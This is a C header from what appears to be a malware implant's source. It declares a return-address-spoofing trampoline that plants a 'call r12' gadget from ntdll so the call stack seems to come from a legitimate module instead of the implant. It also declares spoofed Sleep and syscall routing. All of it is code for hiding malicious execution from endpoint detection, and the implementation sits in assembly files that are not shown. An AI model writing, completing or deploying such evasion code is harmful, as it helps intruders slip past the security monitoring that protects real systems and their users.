#ifndef _CALLSTACK_H
#define _CALLSTACK_H

#include "common.h"

// Patch — return-address-spoofing trampoline (implemented in asm/spoof.asm).
// Calls Function after planting a "call r12" gadget as its return address so
// the call stack unwinds through a legitimate module instead of the implant.
extern PVOID Patch(PVOID Function, SIZE_T nArgs, PVOID gadget, ...);

// Resolve the "call r12" gadget in ntdll once.
BOOL InitCallStackSpoofing(VOID);

// Published to asm/syscalls.asm: when non-NULL, RunSyscall routes its
// return address through this ntdll gadget so the stack unwinds through
// a legitimate module.
extern PVOID qSpoofGadget;

// Sleep with a spoofed return address (falls back to plain Sleep).
VOID SpoofedSleep(DWORD dwMs);

#endif // _CALLSTACK_H
